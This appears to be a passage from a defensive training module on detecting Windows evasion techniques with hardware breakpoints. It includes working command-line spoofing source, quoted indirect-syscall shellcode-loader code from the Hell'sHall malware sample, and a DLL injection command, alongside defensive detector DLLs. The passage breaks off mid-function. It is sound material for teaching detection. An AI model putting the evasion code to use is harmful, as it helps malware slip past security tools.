The following table and diagram describe the bit fields of the `DR7` register, including local and global enable flags for each hardware breakpoint, legacy control flags, reserved bits, and configuration settings that define the `trigger condition` and monitored memory size for each breakpoint from `DR0` to `DR3`.

| Field               | Bits       | Description                                                                 |
|--------------------|------------|-----------------------------------------------------------------------------|
| **L0**             | 0          | Local enable for breakpoint #0 (cleared on task switch)                   |
| **G0**             | 1          | Global enable for breakpoint #0                                            |
| **L1**             | 2          | Local enable for breakpoint #1                                             |
| **G1**             | 3          | Global enable for breakpoint #1                                            |
| **L2**             | 4          | Local enable for breakpoint #2                                             |
| **G2**             | 5          | Global enable for breakpoint #2                                            |
| **L3**             | 6          | Local enable for breakpoint #3                                             |
| **G3**             | 7          | Global enable for breakpoint #3                                            |
| **LE**             | 8          | Local exact breakpoint enable (legacy; always set on modern CPUs)         |
| **GE**             | 9          | Global exact breakpoint enable (legacy; always set on modern CPUs)        |
| **Resv**           | 10         | Reserved (must be written as 1)                                           |
| **RTM**            | 11         | Transactional memory breakpoint (rarely used)                             |
| **IR/SMIE**        | 12         | Reserved/legacy                                                           |
| **GD**             | 13         | General detect: trap on MOV to debug registers |
| **R/W0**           | 16–17      | Condition for breakpoint #0: 00=exec, 01=write, 11=read/write|
| **LEN0**           | 18–19      | Length for breakpoint #0 |
| **R/W1**           | 20–21      | Condition for breakpoint #1                                                 |
| **LEN1**           | 22–23      | Length for breakpoint #1                                                   |
| **R/W2**           | 24–25      | Condition for breakpoint #2                                                 |
| **LEN2**           | 26–27      | Length for breakpoint #2                                                   |
| **R/W3**           | 28–29      | Condition for breakpoint #3                                                 |
| **LEN3**           | 30–31      | Length for breakpoint #3                                                   |

![Diagram of DR7 register bit fields, showing LEN, R/W, GD, and control flags.](images/module-311-047.png)

To better understand how all of this works, let’s explore practical examples of hardware breakpoints combined with VEH that are triggered when a specific memory address is written to or executed.

---

#### Write Access on Address

<div class="card bg-light">
    <div class="card-body">
	  <p class="mb-0">The Visual Studio project <code>Hwbp</code> contains all the code demonstrated here.</p>
    </div>
</div>

In the following example, we want to monitor any write access to the addresses of the variables `var0`, `var1`, `var2`, and `var3`. We cannot monitor more addresses because we are limited to only four hardware breakpoints to store the linear addresses to watch.

We will start by defining our vectored exception handler, whose prototype takes a pointer of type [`EXCEPTION_POINTERS`](https://learn.microsoft.com/en-us/windows/win32/api/winnt/ns-winnt-exception_pointers). Each time an exception of type `EXCEPTION_SINGLE_STEP` occurs, triggered by a hardware breakpoint, we inspect the `DR6` register to determine which debug register was activated. This is done by using bit shifts to check the corresponding flags within `DR6`.

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">The exception handler holds a pointer, <u><code>not a copy</code></u>, to the context of the thread that triggered it (<code>ExceptionInfo->ContextRecord</code>). Modifying this context directly affects the thread's execution when it resumes. For example, if the value of <code>RIP</code> is changed, the thread will continue execution from the new <code>RIP</code> address once it resumes.</p><br>
<p>
Abusing hardware breakpoints for various types of injection and security solution bypasses is a common technique among evasive malware. As demonstrated in <a href="https://www.crowdstrike.com/en-us/blog/crowdstrike-investigates-threat-of-patchless-amsi-bypass-attacks/">this article by CrowdStrike</a>, attackers can leverage debug registers to stealthily intercept and manipulate execution without altering code, enabling them to bypass mechanisms like <a href="https://learn.microsoft.com/en-us/windows/win32/amsi/antimalware-scan-interface-portal">Microsoft’s Antimalware Scan Interface (AMSI)</a>.</p>
    </div>
</div>

Regarding return values, `EXCEPTION_CONTINUE_EXECUTION` tells the system to resume execution `at the point where the exception occurred`, effectively handling it, while `EXCEPTION_CONTINUE_SEARCH` tells the system to `pass the exception to the next handler` in the chain (i.e., the SEH one) as this one didn’t handle it.

```cpp
#include <windows.h>
#include <stdio.h>
#include <intrin.h>

volatile int var0 = 0;   // Watched by DR0
volatile int var1 = 0;   // Watched by DR1
volatile int var2 = 0;   // Watched by DR2
volatile int var3 = 0;   // Watched by DR3

LONG WINAPI ExceptionHandler(EXCEPTION_POINTERS* ExceptionInfo) {
    if (ExceptionInfo->ExceptionRecord->ExceptionCode == EXCEPTION_SINGLE_STEP) {
        DWORD_PTR dr6 = ExceptionInfo->ContextRecord->Dr6;

        if (dr6 & (1 << 0)) printf("[+] DR0 hit! var0 = %d\n", var0);
        if (dr6 & (1 << 1)) printf("[+] DR1 hit! var1 = %d\n", var1);
        if (dr6 & (1 << 2)) printf("[+] DR2 hit! var2 = %d\n", var2);
        if (dr6 & (1 << 3)) printf("[+] DR3 hit! var3 = %d\n", var3);

        // Clear DR6
        ExceptionInfo->ContextRecord->Dr6 = 0;
        return EXCEPTION_CONTINUE_EXECUTION;
    }
    return EXCEPTION_CONTINUE_SEARCH;
}
```

`SetMultipleHardwareBreakpoints` is responsible for configuring the debug registers, including assigning linear addresses to the variables to monitor and setting up the `DR7` register as follows:

1. The `DR7` register is configured to enable four hardware breakpoints using the `L0`, `L1`, `L2`, and `L3` bits, which limit the scope of each breakpoint to the current thread.
2. The trigger condition is set to "write" using the `R/W` bit pairs at positions 16, 20, 24, and 28, as shown in the DR7 layout discussed earlier.
3. The monitored region size is defined by the `LEN` bits at positions 18, 22, 26, and 30, ensuring that any memory write of at least 4 bytes to the corresponding address will raise a debug exception handled by the VEH.

```cpp
void SetMultipleHardwareBreakpoints() {
    CONTEXT ctx = { 0 };
    HANDLE hThread = GetCurrentThread();
    ctx.ContextFlags = CONTEXT_DEBUG_REGISTERS;

    GetThreadContext(hThread, &ctx);

    ctx.Dr0 = (DWORD_PTR)&var0;
    ctx.Dr1 = (DWORD_PTR)&var1;
    ctx.Dr2 = (DWORD_PTR)&var2;
    ctx.Dr3 = (DWORD_PTR)&var3;

    ctx.Dr7 =
        (1 << 0) | (1 << 2) | (1 << 4) | (1 << 6) | // L0, L1, L2, L3 = enabled
        (1 << 16) | (1 << 20) | (1 << 24) | (1 << 28) | // RW = write
        (1 << 18) | (1 << 22) | (1 << 26) | (1 << 30);  // LEN = 4 bytes

    SetThreadContext(hThread, &ctx);
}
```

In the `main` function, the VEH is registered and unregistered using [`AddVectoredExceptionHandler`](https://learn.microsoft.com/en-us/windows/win32/api/errhandlingapi/nf-errhandlingapi-addvectoredexceptionhandler) and [`RemoveVectoredExceptionHandler`](https://learn.microsoft.com/en-us/windows/win32/api/errhandlingapi/nf-errhandlingapi-removevectoredexceptionhandler). Integer values (4 bytes) are then written to the monitored variables.

```cpp
int main() {

    AddVectoredExceptionHandler(1, ExceptionHandler);
    SetMultipleHardwareBreakpoints();

    printf("Writing to variables...\n");
    var0 = 10;
    var1 = 20;
    var2 = 30;
    var3 = 40;

    RemoveVectoredExceptionHandler(ExceptionHandler);
    return 0;
}
```

This immediately triggers the exception handler due to the configured hardware breakpoints.

```shell
C:\>C:\Low-Level-Detectability\Defensive-Artifacts\x64\Release\Hwbp.exe
Writing to variables...
[+] DR0 hit! var0 = 10
[+] DR1 hit! var1 = 20
[+] DR2 hit! var2 = 30
[+] DR3 hit! var3 = 40
```

---

#### Execution Access

In the following example, our goal is to monitor the call to `target_function()`. To achieve this, we configure `DR0` with its address and set up `DR7` to trigger on instruction execution at that address.

The `SetExecutionBreakpoint` function installs a hardware execution breakpoint by storing the address of `target_function` in `DR0`, enabling it locally via bit 0 (L0) in `DR7`, and setting the condition bits (`RW = 00`) to trigger on `code execution`.

To prevent recursive exceptions when the handler itself executes, `DR7` must be cleared to 0 at the beginning of the exception handler.

```cpp
#include <windows.h>
#include <stdio.h>
#include <intrin.h>

__declspec(noinline) void target_function() {
    printf("Inside target_function\n");
}

LONG WINAPI ExceptionHandler(EXCEPTION_POINTERS* ExceptionInfo) {
    if (ExceptionInfo->ExceptionRecord->ExceptionCode == EXCEPTION_SINGLE_STEP) {
        
		printf("[+] Execution breakpoint hit at target_function!\n");
	  
        ExceptionInfo->ContextRecord->Dr6 = 0;
        ExceptionInfo->ContextRecord->Dr7 = 0;
        return EXCEPTION_CONTINUE_EXECUTION;
    }
    return EXCEPTION_CONTINUE_SEARCH;
}

void SetExecutionBreakpoint() {
    CONTEXT ctx = { 0 };
    HANDLE hThread = GetCurrentThread();
    ctx.ContextFlags = CONTEXT_DEBUG_REGISTERS;

    GetThreadContext(hThread, &ctx);

    ctx.Dr0 = (DWORD_PTR)&target_function;
    ctx.Dr7 = (1 << 0)    // L0 = Enable local breakpoint 0
        | (0 << 16)   // RW0 = 00b -> execution
        | (0 << 18);  // LEN0 = 00b = 1 byte (non relevant for execution breakpoints)

    SetThreadContext(hThread, &ctx);
}

int main() {
    AddVectoredExceptionHandler(1, ExceptionHandler);
    SetExecutionBreakpoint();

    printf("Calling target_function...\n");
    target_function();

    RemoveVectoredExceptionHandler(ExceptionHandler);
    return 0;
}
```

As a result, the execution of `target_function` is successfully detected, and the exception handler displays the expected message.

```shell
C:\Users\Administrator>C:\Low-Level-Detectability\Defensive-Artifacts\x64\Release\Hwbp.exe
Calling target_function...
[+] Execution breakpoint hit at target_function!
Inside target_function
```


## Detection Opportunity: Command Line Spoofing (T1564.010)

---

<div class="card bg-light">
    <div class="card-body">
				 <p class="mb-0">Let's navigate to the bottom of this section and click on "<code>Click here to spawn the target system!</code>". 
				   Then, let's RDP into the Target IP using the provided credentials. 
				   The vast majority of the actions/commands covered from this point up to end of this section can be replicated inside the target, offering a more comprehensive grasp of the topics presented. </p>
    </div>
</div>

<u>Within the test VM, we can locate the compiled sample program, and tools at the following paths:</u>

- **ProcParamProtect Visual Studio Project**: `C:\Low-Level-Detectability\Defensive-Artifacts\ProcParamProtect`
- **ProcParamProtect.dll**: `C:\Low-Level-Detectability\Compiled\ProcParamProtect.dll`
- **CommandLineSpoof.exe**: `C:\Low-Level-Detectability\Compiled\CommandLineSpoof.exe`

---

The command line is a `static` piece of data that is not meant to be modified during a process's execution, as it defines the arguments and parameters with which the process was originally launched.

[Command Line Spoofing](https://unprotect.it/technique/process-argument-spoofing/) in Windows (also known as Process Argument Spoofing) is a technique used by attackers or red-team tools to make a process appear as if it was started with a different command line than the one actually used. This is typically done to evade detection or mislead forensic tools that rely on command-line arguments to identify malicious behavior. This technique is documented under the MITRE ATT&CK technique [T1564.010](https://attack.mitre.org/techniques/T1564/010/).

More precisely, this technique targets the `ProcessParameters` structure of type `RTL_USER_PROCESS_PARAMETERS`, located within the PEB (Process Environment Block) of a process. It modifies the `Buffer` of the `CommandLine` member by replacing its original value with a custom string:

```shell
0:005> dt ntdll!_PEB @$peb ProcessParameters->CommandLine.Buffer
   +0x020 ProcessParameters                     : 
      +0x070 CommandLine                           :  "powershell"
         +0x008 Buffer                                : 0x000002d0`0f715c5c  "powershell"
```

Here is the source code of `CommandLineSpoof.exe`, which demonstrates how this technique works by accessing the `ProcessParameters` structure through the PEB and overwriting the original command line with `myapp.exe fake1 fake2 -hidden=lol`.

```cpp
#include <iostream>
#include <Windows.h>
#include <winternl.h>

#pragma comment(lib, "ntdll.lib")

typedef NTSTATUS(WINAPI* NtQueryInformationProcess_t)(HANDLE, PROCESSINFOCLASS, PVOID, ULONG, PULONG);

int main(int argc, char** argv) {

    system("pause");

    RTL_USER_PROCESS_PARAMETERS parameters;

    PVOID pebAddress = (PVOID)__readgsqword(0x60);
    PEB pebLocal;

    // Read PEB from memory
    memcpy(&pebLocal, pebAddress, sizeof(PEB));

    // Read ProcessParameters from memory
    memcpy(&parameters, pebLocal.ProcessParameters, sizeof(RTL_USER_PROCESS_PARAMETERS));

    // New spoofed command line
    WCHAR spoofedCmd[] = L"myapp.exe fake1 fake2 -hidden=lol\0";
    SIZE_T spoofedLen = wcslen(spoofedCmd) * sizeof(WCHAR);

    // Overwrite contents directly in memory
    memcpy(parameters.CommandLine.Buffer, spoofedCmd, spoofedLen);

    // Update the length field
    parameters.CommandLine.Length = (USHORT)spoofedLen;

    // Write back updated fields directly (since we're in our own process)
    memcpy((PBYTE)pebLocal.ProcessParameters + offsetof(RTL_USER_PROCESS_PARAMETERS, CommandLine), &parameters.CommandLine, sizeof(UNICODE_STRING));

    std::wcout << L"Command line spoofed to: " << spoofedCmd << std::endl;
    
    system("pause");

    return 0;
}
```

Once executed, System Informer confirms that the process's command line has been successfully spoofed:

![Command Prompt showing command line spoofed to 'myapp.exe fake1 fake2 -hidden=lol'. Properties window displays the same command line.](images/module-311-048.png)

---

## Defensive DLL Point of View

From a defensive standpoint, our goal is straightforward: we want to monitor write access to the memory address of the `Buffer` field within the `CommandLine` member of `ProcessParameters` in the PEB. However, there is an additional challenge: we intend to implement our detection mechanism within a DLL that will be injected into `CommandLineSpoof.exe`. Since the main thread of `CommandLineSpoof.exe` already exists at the time of injection, we must iterate over the existing threads to retrieve a handle to the `main thread` (or any relevant one) and configure its debug registers accordingly.

To achieve this, we will use the undocumented function `NtGetNextThread`, which allows us to enumerate all `existing` threads within the target process where our DLL is injected. This gives us the ability to obtain a valid handle to each of these threads and configure its debug registers for address-watching purposes.


<div class="card bg-light">
    <div class="card-body">
	  <p class="mb-0">The <code>#pragma comment(lib, "ntdll.lib")</code> directive instructs the linker to link against the <code>ntdll.lib</code> import library, enabling the resolution of the <code>NtGetNextThread</code> function symbol. Even if not documented, it is exported by <code>ntdll.dll</code>.</p></div>
</div>


```cpp
#include <Windows.h>
#include <tlhelp32.h>
#include <winternl.h>
#include <ntstatus.h>
#include <iostream>

#pragma comment(lib, "ntdll.lib")

extern "C" NTSTATUS NTAPI NtGetNextThread(
    HANDLE ProcessHandle,
    HANDLE ThreadHandle,
    ACCESS_MASK DesiredAccess,
    ULONG HandleAttributes,
    ULONG Flags,
    PHANDLE NewThreadHandle
);
```

The `GetCommandLineBufferAddress` function retrieves the address of the buffer containing the command line from the `PEB`, which is obtained from offset `0x60` of the `GS` segment register.

```cpp
PVOID GetCommandLineBufferAddress() {

    PEB peb;
    PVOID pebAddress = (PVOID)__readgsqword(0x60);
   
    memcpy(&peb, pebAddress, sizeof(PEB));

    RTL_USER_PROCESS_PARAMETERS params = { 0 };
    if (!peb.ProcessParameters) {
        OutputDebugStringA("[-] Peb.ProcessParameters is NULL\n");
        return nullptr;
    }

    memcpy(&params, peb.ProcessParameters, sizeof(RTL_USER_PROCESS_PARAMETERS));

    return params.CommandLine.Buffer;
}
```

We then define our exception handler, which checks whether the breakpoint set in `DR0` was triggered by examining `DR6`. If so, it assumes a command line spoofing attempt and immediately terminates the process using `TerminateProcess`.

We also implement the `SetHardwareBreakpoint` function to install a write-access hardware breakpoint on a given thread at a specified address. The function assigns the address to `DR0` and configures `DR7` to enable local breakpoint 0 (`L0`), set the condition to trigger on memory write (`RW0` = `01`), and define the monitored region size as 1 byte (`LEN0` = `00`). This setup ensures that any write operation targeting the specified address raises a debug exception.

```cpp
LONG WINAPI ExceptionHandler(EXCEPTION_POINTERS* ExceptionInfo) {
    if (ExceptionInfo->ExceptionRecord->ExceptionCode == EXCEPTION_SINGLE_STEP) {
        if (ExceptionInfo->ContextRecord->Dr6 & 0x1) {
            OutputDebugStringA("[+] DR0 hit! Write to CommandLine.Buffer detected!\n");
            TerminateProcess(GetCurrentProcess(), 1);
            return EXCEPTION_CONTINUE_EXECUTION;
        }
    }
    return EXCEPTION_CONTINUE_SEARCH;
}

void SetHardwareBreakpoint(HANDLE hThread, PVOID address) {
    CONTEXT ctx = { 0 };
    ctx.ContextFlags = CONTEXT_DEBUG_REGISTERS;

    if (!GetThreadContext(hThread, &ctx)) {
        OutputDebugStringA("[-] GetThreadContext failed\n");
        return;
    }

    ctx.Dr0 = (DWORD_PTR)address;
    ctx.Dr7 = (1 << 0) |             // L0 = 1
        (1 << 16) |                  // RW0 = write
        (0 << 18);                    // LEN0 = 1 byte

    char msg[128];
    sprintf_s(msg, sizeof(msg), "[+] DR0 set to address: 0x%p\n", address);
    OutputDebugStringA(msg);

    if (!SetThreadContext(hThread, &ctx)) {
        OutputDebugStringA("[-] SetThreadContext failed\n");
    }
}
```

In the `DLL_PROCESS_ATTACH` phase of `DllMain`, we aim for full coverage by installing breakpoints on `both existing threads and any new threads` that may be created later. To handle existing threads (such as the main thread), we iterate over all active threads in the current process using the undocumented `NtGetNextThread` function inside a `do-while` loop. For each thread, we obtain a handle and invoke `SetHardwareBreakpoint` to configure the appropriate debug registers.

We also use `DLL_THREAD_ATTACH` to install the hardware breakpoint on newly created threads by calling `GetCurrentThread`, which returns a handle to the calling thread.

```cpp
BOOL APIENTRY DllMain(HMODULE hModule, DWORD reason, LPVOID lpReserved) {
    static PVOID cmdlineBuffer = nullptr;
    static HANDLE vehHandle = nullptr;

    switch (reason) {
    case DLL_PROCESS_ATTACH: {
        DisableThreadLibraryCalls(hModule);

        cmdlineBuffer = GetCommandLineBufferAddress();
        if (!cmdlineBuffer) {
            OutputDebugStringA("[-] Failed to retrieve CommandLine.Buffer address\n");
            return FALSE;
        }

        vehHandle = AddVectoredExceptionHandler(1, ExceptionHandler);
        if (!vehHandle) {
            OutputDebugStringA("[-] Failed to add VEH\n");
            return FALSE;
        }

        HANDLE hThread = NULL;
        HANDLE hNewThread = NULL;
        NTSTATUS status = STATUS_SUCCESS;

        do {
            status = NtGetNextThread(GetCurrentProcess(), hThread,
                THREAD_GET_CONTEXT | THREAD_SET_CONTEXT | THREAD_SUSPEND_RESUME,
                0, 0, &hNewThread);

            if (NT_SUCCESS(status) && hNewThread != GetCurrentThread()) {
                SetHardwareBreakpoint(hNewThread, cmdlineBuffer);

                if (hThread)
                    CloseHandle(hThread);
                hThread = hNewThread;
            }
        } while (NT_SUCCESS(status));

        if (hThread)
            CloseHandle(hThread);

        break;
    }

    case DLL_THREAD_ATTACH: {
        if (cmdlineBuffer) {
            HANDLE hThread = GetCurrentThread();
            SuspendThread(hThread);
            SetHardwareBreakpoint(hThread, cmdlineBuffer);
            ResumeThread(hThread);
        }
        break;
    }

    case DLL_PROCESS_DETACH: {
        if (vehHandle) {
            RemoveVectoredExceptionHandler(vehHandle);
            vehHandle = nullptr;
        }
        break;
    }

    case DLL_THREAD_DETACH:
        break;
    }

    return TRUE;
}
```

Once the DLL is compiled and ready, it is injected into `CommandSpoof.exe` using `InjectDll.exe`.

```shell
C:\> InjectDll.exe /create /path C:\Low-Level-Detectability\Compiled\CommandLineSpoof.exe /dllpath C:\Low-Level-Detectability\Compiled\ProcParamProtect.dll
```

The DLL immediately detects any write access to the address of the command-line buffer and terminates the process on the spot.

```text
[+] DR0 set to address: 0x00000239013126BA
[+] DR0 set to address: 0x00000239013126BA
[+] DR0 set to address: 0x00000239013126BA
[+] DR0 set to address: 0x00000239013126BA
[+] DR0 hit! Write to CommandLine.Buffer detected!
<process started at 18:08:53.437 has terminated with exit code 1>
```

![Command Prompt: DLL injection successful for CommandLineSpoof.exe. DebugView++: Logs show DRO set and write detection to CommandLine.Buffer.](images/module-311-049.png)


# Detection Opportunity: Indirect System Calls (T1106)

---

<div class="card bg-light">
    <div class="card-body">
				 <p class="mb-0">Let's navigate to the bottom of this section and click on "<code>Click here to spawn the target system!</code>". 
				   Then, let's RDP into the Target IP using the provided credentials. 
				   The vast majority of the actions/commands covered from this point up to end of this section can be replicated inside the target, offering a more comprehensive grasp of the topics presented. </p>
    </div>
</div>

<u>Within the test VM, we can locate the compiled sample program, and tools at the following paths:</u>

- **Hell'sHall Visual Studio Project**: `C:\Low-Level-Detectability\Malicious-Artifacts\Hell'sHall`
- **Hell'sHall.exe**: `C:\Low-Level-Detectability\Compiled\Hell'sHall.exe`
- **IndirectSyscallMonitor Visual Studio Project**: `C:\Low-Level-Detectability\Defensive-Artifacts\IndirectSyscallMonitor`
- **IndirectSyscallMonitor.dll**: `C:\Low-Level-Detectability\Compiled\IndirectSyscallMonitor.dll`

---
## Another Inline-Hooks Evasion Trick: Indirect Syscalls

[Indirect System Calls](https://www.crow.rip/nest/mal/dev/inject/syscalls/indirect-syscalls) are another mechanism used to bypass Ntdll-level hooks placed by EDRs and other security solutions. They occur when the program constructs the system call stub with the appropriate Syscall ID for the function it wants to call. Instead of directly calling the syscall instruction, it performs an unconditional `jump` to a "`syscall, ret`" instruction within `ntdll.dll`. As a result, this stealthy method `circumvents` verification by instrumentation callbacks, as the initial `RIP` is clean, as the kernel is intended to return to a `valid return address` contained in `ntdll.dll`.

The following diagram illustrates how this evasion method operates globally:

![Diagram of program using indirect syscalls via ntdll.dll, with kernel handling syscall ID 0x18 for NtAllocateVirtualMemory.](images/module-311-051.png)

To better understand how this technique is employed, let's take [Hell'sHall](https://github.com/Maldev-Academy/HellHall) (by @Maldev-Academy) as an example. It is an open-source malware sample that performs indirect system calls to inject and execute its shellcode into memory.

The shellcode included in `Hell'sHall.exe` spawns a calculator process.

![Command Prompt running 'sHall.exe' with address 0x000001F8CF960000. Calculator app open.](images/module-311-050.png)

The [Hell'sHall assembly procedure](https://github.com/Maldev-Academy/HellHall/blob/4c756a2280f69995839ac907e63c30e4f52bf72d/Hell'sHall/Hell'sHall/AsmHell.asm#L16-L22) constructs the system call stub by setting the value of `EAX` to that of the Syscall ID of the targeted system call, then executes the unconditional `jump` to the syscall instruction address contained within `ntdll.dll`.

```asm
HellHall proc
	mov r10, rcx
	mov eax, dwSSN			 
	jmp qword ptr [qAddr]	
	ret
HellHall endp
```

Feel free to take a closer look at Hell'sHall's source code to see [how the syscall instruction address is calculated](https://github.com/Maldev-Academy/HellHall/blob/4c756a2280f69995839ac907e63c30e4f52bf72d/Hell'sHall/Hell'sHall/HellsHall.c#L160C15-L165C22) and located within `ntdll.dll`, and how the syscall ID is extracted.

Hell'sHall invokes [three system calls](https://github.com/Maldev-Academy/HellHall/blob/4c756a2280f69995839ac907e63c30e4f52bf72d/Hell'sHall/Hell'sHall/main.c#L107C37-L129) through the indirect system calls method, namely `NtAllocateVirtualMemory`, `NtProtectVirtualMemory`, and `NtCreateThreadEx`.

```cpp
	SYSCALL(S.NtAllocateVirtualMemory);
	if ((STATUS = HellHall((HANDLE)-1, &pAddress, 0, &dwSize, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE)) != 0x0) {
		printf("[!] NtAllocateVirtualMemory Failed With Status : 0x%0.8X\n", STATUS);
		return -1;
	}
	
	<SNIP>

	SYSCALL(S.NtProtectVirtualMemory);
	if ((STATUS = HellHall((HANDLE)-1, &pAddress, &dwSize, PAGE_EXECUTE_READ, &dwOld)) != 0x0) {
		printf("[!] NtProtectVirtualMemory Failed With Status : 0x%0.8X\n", STATUS);
		return -1;
	}

	SYSCALL(S.NtCreateThreadEx);
	if ((STATUS = HellHall(&hThread, 0x1FFFFF, NULL, (HANDLE)-1, pAddress, NULL, FALSE, NULL, NULL, NULL, NULL)) != 0x0) {
		printf("[!] NtCreateThreadEx Failed With Status : 0x%0.8X\n", STATUS);
		return -1;
	}
```

---

## Leveraging Hardware Breakpoints for Indirect System Calls Detection

This method has an obvious weakness: when the `jump` to the `syscall` address occurs and `RIP` is within the function stub to which the jump was made, the call stack clearly shows that the invocation of a system call does not originate from an export of `Kernel32.dll` or `Kernelbase.dll`. This clearly indicates that there has been an illegal invocation of the function. From a defensive point of view, what we want to achieve is to ensure that only functions originating from `Kernel32.dll`, `Kernelbase.dll`, or `Ntdll.dll` itself are able to invoke the syscall function.

Let's take a look at how Hell'sHall performs the indirect syscalls from a dynamic analysis approach. We first execute `Hell'sHall.exe` from WinDbg and set a breakpoint on the `ret` instruction within the `NtAllocateVirtualMemory` syscall stub, which is solicited by Hell'sHall:

```shell
0:004> u ntdll!NtAllocateVirtualMemory+0x14 l1
ntdll!NtAllocateVirtualMemory+0x14:
00007ffa`74a8f674 c3              ret

0:004> bp NtAllocateVirtualMemory+0x14
```

We then resume the program execution with `g` and wait for the breakpoint to trigger.

```shell
0:004> g
Breakpoint 1 hit
ntdll!NtAllocateVirtualMemory+0x14:
00007ffa`74a8f674 c3              ret
```

The breakpoint has been triggered, and the execution flow has halted. We are now located in the `NtAllocateVirtualMemory` syscall stub. When unwinding the call stack, we notice something abnormal.

```shell
0:000> k
 # Child-SP          RetAddr               Call Site
**00 000000d7`247dfac8 00007ff6`9a7622ac     ntdll!NtAllocateVirtualMemory+0x14** 
01 000000d7`247dfad0 00007ff6`9a762ee9     Hell_sHall!main+0x14c
02 000000d7`247dfdf0 00007ff6`9a762d8e     Hell_sHall!invoke_main+0x39 
03 000000d7`247dfe40 00007ff6`9a762c4e     Hell_sHall!__scrt_common_main_seh+0x12e 
04 000000d7`247dfeb0 00007ff6`9a762f7e     Hell_sHall!__scrt_common_main+0xe
*** Unable to resolve unqualified symbol in Bp expression 'NtAllocateVirtualMemory+x014'.
05 000000d7`247dfee0 00007ffa`73bc257d     Hell_sHall!mainCRTStartup+0xe 
06 000000d7`247dff10 00007ffa`74a4aa58     KERNEL32!BaseThreadInitThunk+0x1d
07 000000d7`247dff40 00000000`00000000     ntdll!RtlUserThreadStart+0x28
```

At the top of the stack, we observe a legitimate call to `NtAllocateVirtualMemory`, but its caller is neither an export from `KernelBase.dll` nor `Kernel32.dll`; instead, it originates directly from the `main` function. This is highly suspicious, as the main function is not expected to invoke such a low-level and undocumented system call directly. This behavior strongly suggests the presence of an abnormal or potentially malicious system call.

There are two main ways to detect this inline hooking bypass. The first is the traditional approach, which checks the thread’s call stack when a sensitive function like `NtAllocateVirtualMemory` is called. It verifies whether the return address falls within the memory range of `Kernel32.dll`, `KernelBase.dll`, or `Ntdll.dll`.

The second method is similar, but instead of inspecting the stack manually, it uses hardware breakpoints to `monitor execution` and verify whether the return address points to an address within a legitimate calling DLL. This is the method we will seek to implement.

---

## Defensive DLL Implementation

<div class="card bg-light">
    <div class="card-body">
	  <p class="mb-0">The <code>IndirectSyscallMonitor</code> Visual Studio project contains all the code demonstrated here.</p>
    </div>
</div>

The purpose of our defensive DLL is to monitor the address of `NtProtectVirtualMemory` and detect any indirect execution of it by checking whether the return address of the function (pointed to by the stack pointer `RSP`) belongs to one of the known legitimate modules: `KernelBase.dll`, `Kernel32.dll`, or `Ntdll.dll`.

We start by resolving the address of `NtProtectVirtualMemory` using `GetProcAddress`, then declare variables to define the memory boundaries of the three legitimate modules. The `GetModuleAddresses` function retrieves the start and end addresses that delimit the virtual memory region occupied by each module.

```cpp
HMODULE ntdll = GetModuleHandleA("ntdll");
PVOID NtProtect = (PVOID)GetProcAddress(ntdll, "NtProtectVirtualMemory");

PVOID kernel32BaseAddress;
PVOID kernel32EndAddress;

PVOID kernelbaseBaseAddress;
PVOID kernelbaseEndAddress;

PVOID ntdllBaseAddress;
PVOID ntdllEndAddress;

BOOL isAddressContainedInK32(PVOID address) {
    return (DWORD_PTR)address >= (DWORD_PTR)kernel32BaseAddress && (DWORD_PTR)address <= (DWORD_PTR)kernel32EndAddress;
}

BOOL isAddressContainedInKBase(PVOID address) {
    return (DWORD_PTR)address >= (DWORD_PTR)kernelbaseBaseAddress && (DWORD_PTR)address <= (DWORD_PTR)kernelbaseEndAddress;
}

BOOL isAddressContainedInNtdll(PVOID address) {
    return (DWORD_PTR)address >= (DWORD_PTR)ntdllBaseAddress && (DWORD_PTR)address <= (DWORD_PTR)ntdllEndAddress;
}

BOOL GetModuleAddresses(const char* moduleName, PVOID* baseAddressToFill, PVOID* endAddressToFill) {
    HMODULE hModule = GetModuleHandleA(moduleName);
    if (hModule == NULL) {
        printf("[-] Failed to get module handle for %s\n", moduleName);
        return FALSE;
    }

    MODULEINFO moduleInfo;
    if (!GetModuleInformation(GetCurrentProcess(), hModule, &moduleInfo, sizeof(moduleInfo))) {
        printf("[-] Failed to get module information for %s\n", moduleName);
        return FALSE;
    }

    *baseAddressToFill = moduleInfo.lpBaseOfDll;
    *endAddressToFill = (PVOID)((DWORD_PTR)moduleInfo.lpBaseOfDll + moduleInfo.SizeOfImage);

    printf("[+] %s Base Address: 0x%p\n", moduleName, *baseAddressToFill);
    printf("[+] %s End Address : 0x%p\n", moduleName, *endAddressToFill);

    return TRUE;
}
```

As in the examples we saw previously, the `SetHardwareBreakpoint` function sets up a hardware breakpoint to monitor execution access at a specific address by properly configuring the `DR7` register. The target address is stored in `DR0`, and `DR7` sets `RW0` to `00` to indicate that a debug exception should be triggered on instruction execution.

```cpp
void SetHardwareBreakpoint(HANDLE hThread, PVOID address) {
    CONTEXT ctx = { 0 };
    ctx.ContextFlags = CONTEXT_DEBUG_REGISTERS;

    if (!GetThreadContext(hThread, &ctx)) {
        OutputDebugStringA("[-] GetThreadContext failed\n");
        return;
    }

    ctx.Dr0 = (DWORD_PTR)address;

    ctx.Dr7 = (1 << 0) |     // L0 = 1 (enable local breakpoint 0)
        (0 << 16) |    // RW0 = 00 (break on instruction execution)
        (0 << 18);     // LEN0 = 00 (1-byte length)

    char msg[128];
    sprintf_s(msg, sizeof(msg), "[+] DR0 set for execution at: 0x%p\n", address);
    OutputDebugStringA(msg);

    if (!SetThreadContext(hThread, &ctx)) {
        OutputDebugStringA("[-] SetThreadContext failed\n");
    }
}
```

`DR0` will later be set to an address residing in the `NtProtectVirtualMemory` syscall stub within `ntdll.dll`.

The core logic of our defensive DLL is implemented in the exception handler. Once triggered by execution at the monitored address, it checks whether the return address (pointed to by `RSP`) belongs to one of the legitimate modules: `Kernel32.dll`, `KernelBase.dll`, or `ntdll.dll`. If the return address falls outside these modules, the call is flagged as suspicious and an alert is raised.

```cpp
LONG WINAPI exceptionHandler(PEXCEPTION_POINTERS pExceptionInfo) {
    const auto exceptionCode = pExceptionInfo->ExceptionRecord->ExceptionCode;
    const auto exceptionAddr = pExceptionInfo->ExceptionRecord->ExceptionAddress;

    if (exceptionCode == EXCEPTION_SINGLE_STEP &&
        exceptionAddr == (PVOID)((DWORD_PTR)NtProtect + 0x12)) {

        PVOID rsp = (PVOID)pExceptionInfo->ContextRecord->Rsp;
        PVOID caller = *(PVOID*)rsp;

        if (!isAddressContainedInK32(caller) &&
            !isAddressContainedInKBase(caller) &&
            !isAddressContainedInNtdll(caller)) {

